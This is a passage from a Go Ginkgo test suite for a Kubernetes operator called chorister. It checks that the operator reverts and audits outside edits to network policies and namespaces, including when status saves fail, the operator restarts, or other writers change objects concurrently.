		quotas, ranges := &corev1.ResourceQuotaList{}, &corev1.LimitRangeList{}
		Expect(k8sClient.List(ctx, quotas, client.InNamespace(namespace))).To(Succeed())
		Expect(k8sClient.List(ctx, ranges, client.InNamespace(namespace))).To(Succeed())
		Expect(quotas.Items).To(BeEmpty())
		Expect(ranges.Items).To(BeEmpty())
	})

	Describe("while the API server refuses to save any status", func() {
		var refuse bool
		// restart is a new process of chorister.
		restart := func() {
			unsaved.Clear()
			apps = nil
		}
		BeforeEach(func() {
			restart()
			refuse = false
			c = interceptor.NewClient(c, interceptor.Funcs{SubResourceUpdate: func(ctx context.Context, c client.Client, sub string, o client.Object, options ...client.SubResourceUpdateOption) error {
				if refuse {
					return fmt.Errorf("the webhook doesn't answer")
				}
				return c.SubResource(sub).Update(ctx, o, options...)
			}})
		})
		refused := MatchError(ContainSubstring("the webhook doesn't answer"))
		// once leaves out what the log has already, as the chain and the evidence do.
		once := func() []string {
			seen, events := map[string]bool{}, log.GetEvents()
			log.Events = nil
			for _, e := range events {
				if !seen[e.ID] {
					log.Events = append(log.Events, e)
				}
				seen[e.ID] = true
			}
			return said()
		}

		It("are not made up when it saved one and the answer got lost", func() {
			app := newApp()
			settle(app)
			database := func(name string) {
				Expect(k8sClient.Create(ctx, &choristerv1alpha1.ChoDatabase{ObjectMeta: metav1.ObjectMeta{Name: name, Namespace: app.Name + "-pay"},
					Spec: choristerv1alpha1.ChoDatabaseSpec{Application: app.Name, Domain: "pay", Engine: "postgres", Size: "small"}})).To(Succeed())
			}
			database("main")
			settle(app)
			whole := c
			lost := false
			c = interceptor.NewClient(whole, interceptor.Funcs{SubResourceUpdate: func(ctx context.Context, c client.Client, sub string, o client.Object, options ...client.SubResourceUpdateOption) error {
				err := c.SubResource(sub).Update(ctx, o.DeepCopyObject().(client.Object), options...)
				if _, ok := o.(*choristerv1alpha1.ChoApplication); ok && !lost && err == nil {
					lost = true
					return apierrors.NewTimeoutError("the answer got lost", 0)
				}
				return err
			}})
			Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(app), app)).To(Succeed())
			app.Status.CompleteAt = &metav1.Time{Time: time.Now().Add(-2 * completeSaveInterval)} // It saves this about once an hour.
			Expect(k8sClient.Status().Update(ctx, app)).To(Succeed())
			Expect(reconcileOnce(app)).To(MatchError(ContainSubstring("the answer got lost")))
			settle(app)

			By("a database that comes while it looks")
			reads := 0
			c = interceptor.NewClient(whole, interceptor.Funcs{List: func(ctx context.Context, c client.WithWatch, list client.ObjectList, options ...client.ListOption) error {
				_, ok := list.(*choristerv1alpha1.ChoDatabaseList)
				if ok && (&client.ListOptions{}).ApplyOptions(options).Namespace == "" {
					if reads++; reads == 3 { // The first two are for what is there, and the third for what should be.
						database("ledger")
					}
				}
				return c.List(ctx, list, options...)
			}})
			_ = reconcileOnce(app)
			Expect(reads).To(BeNumerically(">=", 3))
			settle(app)
			for _, e := range log.GetEvents() {
				Expect(e.Action).NotTo(Equal(actionRulesChanged), "%v", e.Details)
			}
			policy := cilium("CiliumNetworkPolicy", app.Name+"-pay", "databases")
			Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(policy), policy)).To(Succeed())
			Expect(fmt.Sprint(policy.Object["spec"])).To(ContainSubstring("pay-ledger-patroni"))
		})

		// An event about what comes again and again waits, and is late then. It must not be there twice with two times.
		It("have one event if it waited, and chorister died after it wrote that one", func() {
			app := newApp()
			settle(app)
			mine := cilium("CiliumNetworkPolicy", app.Name+"-pay", "mine")
			for range 2*maxRepeats + 2 {
				mine.SetResourceVersion("")
				mine.SetUID("")
				Expect(k8sClient.Create(ctx, mine)).To(Succeed())
				Expect(reconcileOnce(app)).To(Succeed())
				Expect(k8sClient.Delete(ctx, mine)).To(Succeed())
				Expect(reconcileOnce(app)).To(Succeed())
			}
			log.Events = nil
			for thing, r := range app.Status.Rules.Repeated {
				r.Last = metav1.NewTime(time.Now().Add(-repeatInterval))
				app.Status.Rules.Repeated[thing] = r
			}
			Expect(k8sClient.Status().Update(ctx, app)).To(Succeed())
			restart()
			refuse = true
			Expect(reconcileOnce(app)).To(refused)
			Expect(log.GetEvents()).NotTo(BeEmpty(), "it isn't in the log yet, so this shows nothing")

			restart()
			refuse = false
			app.Annotations = map[string]string{"somebody": "changed it"} // The application has another version now.
			Expect(k8sClient.Update(ctx, app)).To(Succeed())
			settle(app)
			waited := map[string]int{}
			for _, e := range log.GetEvents() {
				if e.Details[repeatedDetail] != "" {
					waited[e.ID]++
				}
			}
			Expect(waited).To(HaveLen(1), "each ID is an event of its own for whoever reads the log")
		})

		for _, dies := range []bool{false, true} {
			for _, kind := range []string{"domain", "sandbox", "ChoNetwork"} {
				It(fmt.Sprintf("are undone at once and have one event each in a %s, dies: %v", kind, dies), func() {
					app := newApp()
					settle(app)
					var obj client.Object = app
					namespace, name := app.Name+"-pay", "default-deny"
					switch kind {
					case "sandbox":
						obj, namespace = newSandbox(app.Name), app.Name+"-pay-sandbox-al"
					case "ChoNetwork":
						obj, name = newNetwork(app.Name), "out-egress"
					}
					settle(obj)
					log.Events = nil
					rule := func() *unstructured.Unstructured {
						o := cilium("CiliumNetworkPolicy", namespace, name)
						if name == "default-deny" {
							o.SetGroupVersionKind(networkingv1.SchemeGroupVersion.WithKind("NetworkPolicy"))
						}
						ExpectWithOffset(1, k8sClient.Get(ctx, client.ObjectKeyFromObject(o), o)).To(Succeed())
						return o
					}
					asItWas := rule().Object["spec"]
					loosen := func(port string) {
						o := rule()
						if port == "" {
							o.SetLabels(map[string]string{"by": "somebody"}) // This leaves its generation as it is.
							ExpectWithOffset(1, k8sClient.Update(ctx, o)).To(Succeed())
							return
						}
						o.Object["spec"].(map[string]any)["egress"] = []any{map[string]any{"toPorts": []any{map[string]any{"ports": []any{map[string]any{"port": port, "protocol": "TCP"}}}}}}
						if name == "default-deny" {
							number, _ := strconv.ParseInt(port, 10, 64)
							o.Object["spec"].(map[string]any)["egress"] = []any{map[string]any{"ports": []any{map[string]any{"port": number, "protocol": "TCP"}}}}
						}
						ExpectWithOffset(1, k8sClient.Update(ctx, o)).To(Succeed())
					}

					refuse = true
					for _, port := range []string{"6661", "", "6662"} {
						loosen(port)
						for range 3 {
							Expect(reconcileOnce(obj)).To(refused)
							Expect(rule().Object["spec"]).To(Equal(asItWas))
							Expect(rule().GetLabels()).To(HaveKey(labelApplication))
							if dies {
								restart()
							}
						}
					}
					refuse = false
					settle(obj)
					var found []string
					events := map[string]bool{}
					for _, e := range log.GetEvents() {
						if e.Action == actionRulesChanged && !events[e.ID] {
							events[e.ID] = true
							found = append(found, e.Details["found."+rule().GetKind()+"."+name])
						}
					}
					Expect(found).To(HaveExactElements(ContainSubstring("6661"), Not(ContainSubstring("666")), ContainSubstring("6662")))
				})
			}
		}

		It("say that it can have been chorister itself, if it died after it put a rule back and before it could save that", func() {
			app := newApp()
			for _, host := range []string{"b.example.com", "c.example.com", "d.example.com"} {
				app.Spec.Policy.Network.Egress.Allowlist = append(app.Spec.Policy.Network.Egress.Allowlist, choristerv1alpha1.EgressTarget{Host: host, Port: 443})
			}
			Expect(k8sClient.Update(ctx, app)).To(Succeed())
			approved(app)
			settle(app)
			network := newNetwork(app.Name)
			settle(network)
			log.Events = nil
			rule := func() *unstructured.Unstructured {
				GinkgoHelper()
				o := cilium("CiliumNetworkPolicy", app.Name+"-pay", "out-egress")
				Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(o), o)).To(Succeed())
				return o
			}
			writes := func(who, port string) {
				GinkgoHelper()
				o := rule()
				o.Object["spec"].(map[string]any)["egress"] = []any{map[string]any{"toPorts": []any{map[string]any{"ports": []any{map[string]any{"port": port, "protocol": "TCP"}}}}}}
				Expect(k8sClient.Update(ctx, o, client.FieldOwner(who))).To(Succeed())
			}
			dies := func() {
				GinkgoHelper()
				refuse = true
				Expect(reconcileOnce(network)).To(refused)
				restart()
				refuse = false
			}
			declares := func(host string) {
				GinkgoHelper()
				network.Spec.Egress.Allowlist = []string{host}
				Expect(k8sClient.Update(ctx, network)).To(Succeed())
			}
			clients := func() (all []string) {
				GinkgoHelper()
				settle(network)
				seen := map[string]bool{} // While chorister can't save it, the log gets it more than once.
				for _, e := range log.GetEvents() {
					if e.Action == actionRulesChanged && !seen[e.ID] {
						seen[e.ID] = true
						client, _, _ := strings.Cut(e.Details["client"], " at 20")
						all = append(all, client)
					}
				}
				log.Events = nil
				before := network.ResourceVersion
				aPast()
				settle(network)
				Expect(network.ResourceVersion).To(Equal(before))
				return all
			}

			By("something else is declared then")
			writes("kubectl-edit", "6661")
			aPast()
			dies()
			declares("b.example.com")
			Expect(clients()).To(Equal([]string{"kubectl-edit"}), "chorister put back what it had on record, and nobody did anything else")

			By("somebody writes it under chorister's name after that")
			writes("kubectl-edit", "6662")
			aPast()
			dies()
			writes(ourName(), "6663")
			declares("c.example.com")
			Expect(clients()).To(ConsistOf("kubectl-edit", perhapsOurs))

			By("somebody writes it under another name after that")
			writes("kubectl-edit", "6664")
			dies()
			aPast()
			writes("eve", "6665")
			declares("d.example.com")
			Expect(clients()).To(ConsistOf("kubectl-edit", "eve"))

			By("a webhook changes what chorister puts back")
			writes("kubectl-edit", "6666")
			aPast()
			webhook = func(policy *unstructured.Unstructured) {
				if policy.GetName() == "out-egress" {
					policy.Object["spec"].(map[string]any)["description"] = "from a webhook"
				}
			}
			dies()
			webhook = nil
			Expect(clients()).To(ConsistOf("kubectl-edit", perhapsOurs))

			By("nobody stops, and somebody takes chorister's name")
			writes(ourName(), "6667")
			Expect(clients()).To(Equal([]string{"somebody " + underOurName}))
		})

		It("are on record also if they are gone before a status can be saved", func() {
			app := newApp()
			settle(app)
			Expect(said()).To(BeEmpty())
			mine := cilium("CiliumNetworkPolicy", app.Name+"-pay", "mine")
			what := "CiliumNetworkPolicy " + app.Name + "-pay/mine"
			comesAndGoes := func(name string) {
				mine = cilium("CiliumNetworkPolicy", app.Name+"-pay", name)
				Expect(k8sClient.Create(ctx, mine)).To(Succeed())
				Expect(reconcileOnce(app)).NotTo(Succeed())
				Expect(reconcileOnce(app)).NotTo(Succeed())
				Expect(k8sClient.Delete(ctx, mine)).To(Succeed())
				Expect(reconcileOnce(app)).NotTo(Succeed())
			}
			both := []string{"pay: ForeignNetworkPolicyFound " + what, "pay: ForeignNetworkPolicyGone " + what}

			By("with a log")
			refuse = true
			comesAndGoes("mine")
			refuse = false
			settle(app)
			Expect(once()).To(Equal(both))

			By("and with a log that is down, while somebody else changes the application, twice the same")
			refuse, log.broken = true, true
			comesAndGoes("mine")
			comesAndGoes("mine")
			app.Labels = map[string]string{"by": "somebody"}
			Expect(k8sClient.Update(ctx, app)).To(Succeed())
			approved(app)
			Expect(reconcileOnce(app)).To(refused)
			refuse, log.broken = false, false
			settle(app)
			Expect(once()).To(Equal(append(both, both...)))

			By("and with a restart before the status can be saved")
			refuse = true
			Expect(k8sClient.Create(ctx, cilium("CiliumNetworkPolicy", app.Name+"-pay", "mine"))).To(Succeed())
			Expect(reconcileOnce(app)).To(refused)
			restart()
			Expect(reconcileOnce(app)).To(refused)
			refuse = false
			settle(app)
			Expect(once()).To(Equal(both[:1]))
		})

		It("don't make the deletion of a namespace look like two", func() {
			app := newApp()
			settle(app)
			namespace := app.Name + "-pay"
			app.Spec.Domains = app.Spec.Domains[1:]
			Expect(k8sClient.Update(ctx, app)).To(Succeed())
			approved(app)
			whole := c
			c = interceptor.NewClient(whole, interceptor.Funcs{Delete: func(ctx context.Context, c client.WithWatch, o client.Object, options ...client.DeleteOption) error {
				if _, ok := o.(*corev1.Namespace); ok {
					return fmt.Errorf("not now")
				}
				return c.Delete(ctx, o, options...)
			}})
			for range 2 {
				Expect(reconcileOnce(app)).To(MatchError(ContainSubstring("not now")))
				open(deny(namespace))
			}
			c = whole
			settle(app)
			ids := map[string]bool{}
			for _, e := range log.GetEvents() {
				if e.Action == "DomainNamespaceDeleted" {
					ids[e.ID] = true
				}
			}
			Expect(ids).To(HaveLen(1))
		})

		It("close what a ChoNetwork no longer declares", func() {
			app := newApp()
			settle(app)
			network := newNetwork(app.Name)
			settle(network)
			network.Spec.Egress = nil
			Expect(k8sClient.Update(ctx, network)).To(Succeed())
			refuse = true
			Expect(reconcileOnce(network)).To(refused)
			Expect(ciliumPolicyNames(app.Name + "-pay")).NotTo(ContainElement("out-egress"))
			refuse = false
			settle(network)
			events := log.GetEvents()
			Expect(events[len(events)-1].Details["closed"]).To(ContainSubstring("api.example.com"))
		})
	})

	Describe("while somebody else writes the object all the time", func() {
		var each, always func() // after an application is read and before the first try to save a status, and before every try
		BeforeEach(func() {
			each, always = func() {}, func() {}
			read := func(ctx context.Context, c client.WithWatch, key client.ObjectKey, o client.Object, options ...client.GetOption) error {
				err := c.Get(ctx, key, o, options...)
				if _, ok := o.(*choristerv1alpha1.ChoApplication); ok {
					each() // Before anything is compared with what was read.
				}
				return err
			}
			c = interceptor.NewClient(c, interceptor.Funcs{Get: read, SubResourceUpdate: func(ctx context.Context, c client.Client, sub string, o client.Object, options ...client.SubResourceUpdateOption) error {
				if _, again := o.(*unstructured.Unstructured); !again {
					each()
				}
				always()
				return c.SubResource(sub).Update(ctx, o, options...)
			}})
		})
		writes := 0
		write := func(obj client.Object) func() {
			return func() {
				writes++
				patch := fmt.Sprintf(`{"metadata":{"annotations":{"test/n":"%d"}}}`, writes)
				copied := obj.DeepCopyObject().(client.Object)
				Expect(k8sClient.Patch(ctx, copied, client.RawPatch(types.MergePatchType, []byte(patch)))).To(Succeed())
			}
		}

		It("are followed and recorded at the first try", func() {
			app := newApp()
			settle(app)
			network := newNetwork(app.Name)
			settle(network)
			log.Events = nil

			By("a ChoNetwork")
			each = write(network)
			network.Spec.Egress = nil
			Expect(k8sClient.Update(ctx, network)).To(Succeed())
			Expect(reconcileOnce(network)).To(Succeed())
			Expect(ciliumPolicyNames(app.Name + "-pay")).NotTo(ContainElement("out-egress"))
			Expect(network.Status.Audited.Generation).To(Equal(network.Generation))

			By("an application, and a policy of somebody else in it")
			each = func() {}
			settle(app)
			Expect(k8sClient.Create(ctx, cilium("CiliumNetworkPolicy", app.Name+"-pay", "mine"))).To(Succeed())
			each = write(app)
			app.Spec.Domains[0].Consumes = nil
			Expect(k8sClient.Update(ctx, app)).To(Succeed())
			approved(app)
			Expect(reconcileOnce(app)).To(Succeed())
			Expect(k8sClient.Get(ctx, keyOf(app.Name+"-pay", "allow-egress-to-auth-8080"), &networkingv1.NetworkPolicy{})).NotTo(Succeed())
			Expect(app.Status.Audited.Generation).To(Equal(app.Generation))
			Expect(app.Status.Audited.Pending).To(BeEmpty())
			Expect(said()).To(ContainElement(ContainSubstring("ForeignNetworkPolicyFound")))

			By("the ChoCluster")
			cluster := &choristerv1alpha1.ChoCluster{ObjectMeta: metav1.ObjectMeta{Name: fmt.Sprintf("busy%d", run), Namespace: "default"}}
			Expect(k8sClient.Create(ctx, cluster)).To(Succeed())
			DeferCleanup(func() {
				each, always = func() {}, func() {}
				deleteCluster(cluster)
			})
			each = write(cluster)
			_ = reconcileOnce(cluster) // Not everything that it applies can be had here.
			Expect(cluster.Status.Audited).NotTo(BeNil())
			Expect(cluster.Status.Audited.Generation).To(Equal(cluster.Generation))
			Expect(cluster.Status.Audited.Pending).To(BeEmpty())
		})

		It("go by the spec that was read, and leave the finalizer of somebody else", func() {
			app := newApp()
			settle(app)
			network := newNetwork(app.Name)
			first := true
			each = func() {
				if !first {
					return
				}
				first = false
				other := &choristerv1alpha1.ChoNetwork{}
				Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(network), other)).To(Succeed())
				other.Spec.Egress.Allowlist = []string{"api.example.com", "other.example.com"}
				other.Finalizers = append(other.Finalizers, "example.com/theirs")
				Expect(k8sClient.Update(ctx, other)).To(Succeed())
			}
			Expect(reconcileOnce(network)).To(Succeed())
			Expect(network.Generation).To(BeEquivalentTo(2))
			Expect(network.Status.Audited.Generation).To(BeEquivalentTo(1))
			Expect(network.Finalizers).To(ConsistOf("example.com/theirs", choristerv1alpha1.NetworkFinalizer))
			settle(network)
			Expect(network.Status.Audited.Generation).To(BeEquivalentTo(2))
			Expect(k8sClient.Delete(ctx, network)).To(Succeed())
			Expect(reconcileOnce(network)).To(Succeed())
			Expect(network.Finalizers).To(ConsistOf("example.com/theirs"))
			network.Finalizers = nil
			Expect(k8sClient.Update(ctx, network)).To(Succeed())
		})

		It("don't keep a path open, however often it is written", func() {
			app := newApp()
			settle(app)
			network := newNetwork(app.Name)
			settle(network)
			network.Spec.Egress = nil
			Expect(k8sClient.Update(ctx, network)).To(Succeed())
			always = write(network)
			Expect(reconcileOnce(network)).To(MatchError(ContainSubstring("others change the ChoNetwork too often")))
			Expect(ciliumPolicyNames(app.Name + "-pay")).NotTo(ContainElement("out-egress"))

			always = func() {}
			settle(app)
			app.Spec.Domains[0].Consumes = nil
			Expect(k8sClient.Update(ctx, app)).To(Succeed())
			approved(app)
			always = write(app)
			Expect(k8sClient.Create(ctx, cilium("CiliumNetworkPolicy", app.Name+"-pay", "mine"))).To(Succeed())
			Expect(reconcileOnce(app)).To(MatchError(ContainSubstring("others change the ChoApplication too often")))
			Expect(k8sClient.Get(ctx, keyOf(app.Name+"-pay", "allow-egress-to-auth-8080"), &networkingv1.NetworkPolicy{})).NotTo(Succeed())
		})
	})

	It("aren't needed to close what a ChoNetwork opens in a domain that was taken out, which chorister never opens either", func() {
		app := newApp()
		app.Spec.Domains[0].Sensitivity, app.Spec.Policy.Compliance = "restricted", "regulated"
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		looks := func(network client.Object) []string {
			for range 3 {
				_ = reconcileOnce(app) // Its last backup is missing, and nobody encrypts the traffic in this test.
				Expect(reconcileOnce(network)).To(Succeed())
			}
			names := []string{}
			for _, gvk := range []schema.GroupVersionKind{httpRouteKind, {Group: "cilium.io", Version: "v2", Kind: "CiliumNetworkPolicy"}} {
				list := &unstructured.UnstructuredList{}
				list.SetGroupVersionKind(gvk.GroupVersion().WithKind(gvk.Kind + "List"))
				Expect(k8sClient.List(ctx, list, client.InNamespace(network.GetNamespace()))).To(Succeed())
				for i := range list.Items {
					if strings.HasPrefix(list.Items[i].GetName(), network.GetName()+"-") {
						names = append(names, gvk.Kind+"/"+list.Items[i].GetName())
					}
				}
			}
			return names
		}
		for range 3 {
			_ = reconcileOnce(app)
		}
		network := newNetwork(app.Name)
		Expect(looks(network)).To(Equal([]string{"CiliumNetworkPolicy/out-egress"}), "nothing comes into a restricted domain")
		waitingDatabase(app, "pay")
		app.Spec.Domains = app.Spec.Domains[1:]
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		Expect(looks(network)).To(BeEmpty())
		Expect(meta.FindStatusCondition(network.Status.Conditions, "Ready")).To(HaveField("Message", ContainSubstring(`domain "pay" isn't part of application`)))
	})

	It("get on record in a domain that was taken out and that isn't deleted yet though chorister let go of it", func() {
		app := newApp()
		settle(app)
		namespace, refuses := app.Name+"-auth", true
		c = interceptor.NewClient(c, interceptor.Funcs{Delete: func(ctx context.Context, inner client.WithWatch, o client.Object, options ...client.DeleteOption) error {
			says := &client.DeleteOptions{} // The rule lets a dry run pass. If it doesn't, chorister doesn't let go.
			says.ApplyOptions(options)
			if _, ok := o.(*corev1.Namespace); ok && refuses && len(says.DryRun) == 0 {
				return apierrors.NewForbidden(schema.GroupResource{Resource: "namespaces"}, o.GetName(), fmt.Errorf("a rule of somebody else"))
			}
			return inner.Delete(ctx, o, options...)
		}})
		app.Spec.Domains = app.Spec.Domains[:1] // without auth
		app.Spec.Domains[0].Consumes = nil
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		looks := func() {
			GinkgoHelper()
			for range 3 {
				Expect(reconcileOnce(app)).To(MatchError(ContainSubstring("a rule of somebody else")))
			}
		}
		looks()
		Expect(said()).To(BeEmpty())
		Expect(app.Status.NamespaceUIDs).NotTo(HaveKey("auth"))

		Expect(k8sClient.Create(ctx, cilium("CiliumNetworkPolicy", namespace, "own"))).To(Succeed())
		Expect(k8sClient.Create(ctx, &rbacv1.RoleBinding{ObjectMeta: metav1.ObjectMeta{Name: "mine", Namespace: namespace},
			RoleRef:  rbacv1.RoleRef{APIGroup: rbacv1.GroupName, Kind: "ClusterRole", Name: "view"},
			Subjects: []rbacv1.Subject{{Kind: "User", APIGroup: rbacv1.GroupName, Name: "mallory"}}})).To(Succeed())
		looks()
		Expect(said()).To(ConsistOf("auth: ForeignNetworkPolicyFound CiliumNetworkPolicy "+namespace+"/own", "auth: "+onlyMemberships.found+" RoleBinding "+namespace+"/mine"))
		Expect(isolated(app.Status.Conditions).Status).To(Equal(metav1.ConditionFalse))
		Expect(meta.FindStatusCondition(app.Status.Conditions, onlyPromoted.condition)).To(HaveField("Status", metav1.ConditionUnknown))

		refuses = false
		for range 3 {
			Expect(reconcileOnce(app)).To(Succeed())
		}
		Expect(said()).NotTo(ContainElement(ContainSubstring("was deleted")))
	})

	// takeOut takes every domain but the first out of app.
	takeOut := func(app *choristerv1alpha1.ChoApplication) {
		GinkgoHelper()
		app.Spec.Domains = app.Spec.Domains[:1]
		app.Spec.Domains[0].Consumes = nil
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
	}
	It("are on record as deleted also after chorister once couldn't delete their namespace", func() {
		app := newApp()
		settle(app)
		said()
		namespace, fails, declared := app.Name+"-auth", true, app.Spec.DeepCopy()
		c = interceptor.NewClient(c, interceptor.Funcs{Delete: func(ctx context.Context, inner client.WithWatch, o client.Object, options ...client.DeleteOption) error {
			says := (&client.DeleteOptions{}).ApplyOptions(options)
			if _, is := o.(*corev1.Namespace); is && fails && len(says.DryRun) == 0 {
				return apierrors.NewInternalError(fmt.Errorf("the API server stopped just now"))
			}
			return inner.Delete(ctx, o, options...)
		}})
		takeOut(app)
		Expect(reconcileOnce(app)).NotTo(Succeed())
		Expect(app.Status.DeletedNamespaces).To(HaveKey("auth"))
		app.Spec, fails = *declared, false
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		settle(app)
		Expect(app.Status.DeletedNamespaces).To(BeEmpty())
		said()

		Expect(k8sClient.Delete(ctx, deny(namespace))).To(Succeed()) // by somebody, and then the namespace, too
		ns := &corev1.Namespace{}
		Expect(k8sClient.Get(ctx, client.ObjectKey{Name: namespace}, ns)).To(Succeed())
		again := &corev1.Namespace{ObjectMeta: metav1.ObjectMeta{Name: namespace, Labels: ns.Labels, Annotations: ns.Annotations}}
		Expect(k8sClient.Delete(ctx, ns)).To(Succeed())
		Expect(k8sClient.Get(ctx, client.ObjectKey{Name: namespace}, ns)).To(Succeed())
		Expect(k8sClient.DeleteAllOf(ctx, &networkingv1.NetworkPolicy{}, client.InNamespace(namespace))).To(Succeed())
		ns.Spec.Finalizers = nil
		Expect(k8sClient.SubResource("finalize").Update(ctx, ns)).To(Succeed())
		Expect(k8sClient.Create(ctx, again)).To(Succeed())
		for range 3 {
			_ = reconcileOnce(app)
		}
		Expect(said()).To(ContainElement(ContainSubstring("NetworkPolicy " + namespace + "/default-deny was deleted.")))
	})

	It("leave the status alone while two domains wait for a last backup", func() {
		app := newApp()
		app.Spec.Domains = append(app.Spec.Domains, choristerv1alpha1.DomainSpec{Name: "web"})
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		settle(app)
		for _, domain := range []string{"auth", "web"} { // StackGres makes such a volume, and envtest has no StackGres.
			Expect(k8sClient.Create(ctx, &corev1.PersistentVolumeClaim{ObjectMeta: metav1.ObjectMeta{Namespace: app.Name + "-" + domain, Name: "data", Labels: map[string]string{"stackgres.io/cluster-name": domain + "-main"}},
				Spec: corev1.PersistentVolumeClaimSpec{AccessModes: []corev1.PersistentVolumeAccessMode{corev1.ReadWriteOnce},
					Resources: corev1.VolumeResourceRequirements{Requests: corev1.ResourceList{corev1.ResourceStorage: resource.MustParse("1Gi")}}}})).To(Succeed())
		}
		takeOut(app)
		for range 4 {
			Expect(reconcileOnce(app)).To(MatchError(And(ContainSubstring("auth"), ContainSubstring("web"))))
		}
		version := app.ResourceVersion
		for range 12 { // The order of a map is another one each time.
			Expect(reconcileOnce(app)).NotTo(Succeed())
			Expect(app.ResourceVersion).To(Equal(version), "each change wakes chorister again")
		}
	})

	It("don't make what a promotion brought look like somebody's own work after a rule refused to delete the namespace", func() {
		app := newApp()
		settle(app)
		compute := &choristerv1alpha1.ChoCompute{ObjectMeta: metav1.ObjectMeta{Name: "api", Namespace: app.Name + "-auth"},
			Spec: choristerv1alpha1.ChoComputeSpec{Application: app.Name, Domain: "auth", Image: "a:1"}}
		Expect(k8sClient.Create(ctx, compute)).To(Succeed())
		content, err := promotionContent{{"ChoCompute", compute}}.summary()
		Expect(err).NotTo(HaveOccurred())
		Expect(k8sClient.Get(ctx, client.ObjectKeyFromObject(app), app)).To(Succeed())
		app.Status.Promoted = map[string]choristerv1alpha1.LastPromotion{"auth": {Request: "r1", Resources: []choristerv1alpha1.PromotedComponent{{PromotedResource: content.Resources[0], UID: string(compute.UID)}}}}
		Expect(k8sClient.Status().Update(ctx, app)).To(Succeed())
		settle(app)
		said()
		refuses := true
		c = interceptor.NewClient(c, interceptor.Funcs{Delete: func(ctx context.Context, inner client.WithWatch, o client.Object, options ...client.DeleteOption) error {
			if _, ok := o.(*corev1.Namespace); ok && refuses {
				return apierrors.NewForbidden(schema.GroupResource{Resource: "namespaces"}, o.GetName(), fmt.Errorf("a rule of somebody else"))
			}
			return inner.Delete(ctx, o, options...)
		}})
		before := app.Spec.DeepCopy()
		takeOut(app)
		for range 3 {
			Expect(reconcileOnce(app)).To(MatchError(ContainSubstring("a rule of somebody else")))
		}
		version := app.ResourceVersion
		Expect(reconcileOnce(app)).NotTo(Succeed())
		Expect(app.ResourceVersion).To(Equal(version))
		Expect(said()).To(BeEmpty())

		app.Spec, refuses = *before, false
		Expect(k8sClient.Update(ctx, app)).To(Succeed())
		approved(app)
		for range 3 {
			Expect(reconcileOnce(app)).To(Succeed())
		}
		Expect(said()).To(BeEmpty())
		Expect(meta.FindStatusCondition(app.Status.Conditions, onlyPromoted.condition)).To(HaveField("Status", metav1.ConditionTrue))
	})

	DescribeTable("aren't what went with a namespace that chorister deleted, when there is another one with its name", func(declaredAgain bool) {
		app := newApp()
		settle(app)
		said()
		namespace, was, before := app.Name+"-auth", &corev1.Namespace{}, app.Spec.DeepCopy()
		Expect(k8sClient.Get(ctx, client.ObjectKey{Name: namespace}, was)).To(Succeed())
		takeOut(app)
		Expect(reconcileOnce(app)).To(Succeed())

		// envtest has nothing that empties a namespace and ends it.
		ns := &corev1.Namespace{}
		Expect(k8sClient.Get(ctx, client.ObjectKey{Name: namespace}, ns)).To(Succeed())
		Expect(ns.DeletionTimestamp).NotTo(BeNil())
		Expect(k8sClient.DeleteAllOf(ctx, &networkingv1.NetworkPolicy{}, client.InNamespace(namespace))).To(Succeed())
		ns.Spec.Finalizers = nil
		Expect(k8sClient.SubResource("finalize").Update(ctx, ns)).To(Succeed())
		if declaredAgain {
			app.Spec = *before
			Expect(k8sClient.Update(ctx, app)).To(Succeed())
			approved(app)
		}
		Expect(k8sClient.Create(ctx, &corev1.Namespace{ObjectMeta: metav1.ObjectMeta{Name: namespace, Labels: was.Labels, Annotations: was.Annotations}})).To(Succeed())
		for range 3 {
			_ = reconcileOnce(app)
		}
		Expect(said()).To(BeEmpty())
		if !declaredAgain {
			return
		}
		By("but what somebody deletes in the new one is")
		Expect(k8sClient.Delete(ctx, &networkingv1.NetworkPolicy{ObjectMeta: metav1.ObjectMeta{Namespace: namespace, Name: "default-deny"}})).To(Succeed())
		Expect(reconcileOnce(app)).To(Succeed())
		Expect(said()).To(ConsistOf(ContainSubstring("default-deny was deleted")))
	},
		Entry("made from a copy", false),
		Entry("made from a copy, and the domain is declared again", true))

	opens := func(policy *networkingv1.NetworkPolicy) error {
		policy.Spec.Egress = append(policy.Spec.Egress, networkingv1.NetworkPolicyEgressRule{})
		return k8sClient.Update(ctx, policy, client.FieldOwner("mallory"))
	}
	DescribeTable("name who did it, also when that comes while chorister looks at something else", func(name string) {
		app := newApp()
		settle(app)
		said()
		namespace := app.Name + "-pay"
		ways := func() *networkingv1.NetworkPolicy {
			policy := &networkingv1.NetworkPolicy{}
			ExpectWithOffset(1, k8sClient.Get(ctx, keyOf(namespace, name), policy)).To(Succeed())
			return policy
		}
		before, opened := ways().Spec, false
		c = interceptor.NewClient(c, interceptor.Funcs{SubResourceUpdate: func(ctx context.Context, inner client.Client, sub string, o client.Object, options ...client.SubResourceUpdateOption) error {
			err := inner.SubResource(sub).Update(ctx, o, options...)
			if !opened && err == nil { // The look at the policies is over, and what it found is saved.
				opened = true
				policy := ways()
				policy.Spec.Egress = []networkingv1.NetworkPolicyEgressRule{{}}
				Expect(k8sClient.Update(ctx, policy, client.FieldOwner("mallory"))).To(Succeed())
			}
			return err
		}})
		own := cilium("CiliumNetworkPolicy", namespace, "own")
		Expect(k8sClient.Create(ctx, own)).To(Succeed())
		Expect(reconcileOnce(app)).To(Succeed())
		Expect(opened).To(BeTrue())
		Expect(said()).To(Equal([]string{"pay: ForeignNetworkPolicyFound CiliumNetworkPolicy " + namespace + "/own"}))

		Expect(reconcileOnce(app)).To(Succeed())
		Expect(ways().Spec).To(Equal(before))
		var details map[string]string
		for _, e := range log.GetEvents() {
			if e.Action == actionRulesChanged {
				details = e.Details
			}
		}
		Expect(details).To(And(HaveKeyWithValue("client", HavePrefix("mallory at ")), HaveKeyWithValue("found.NetworkPolicy."+name, ContainSubstring(`"egress":[{}]`))))
		settle(app)
		Expect(said()).To(Equal([]string{"pay: NetworkPolicy " + namespace + "/" + name + " was changed. chorister put it back"}))
	},
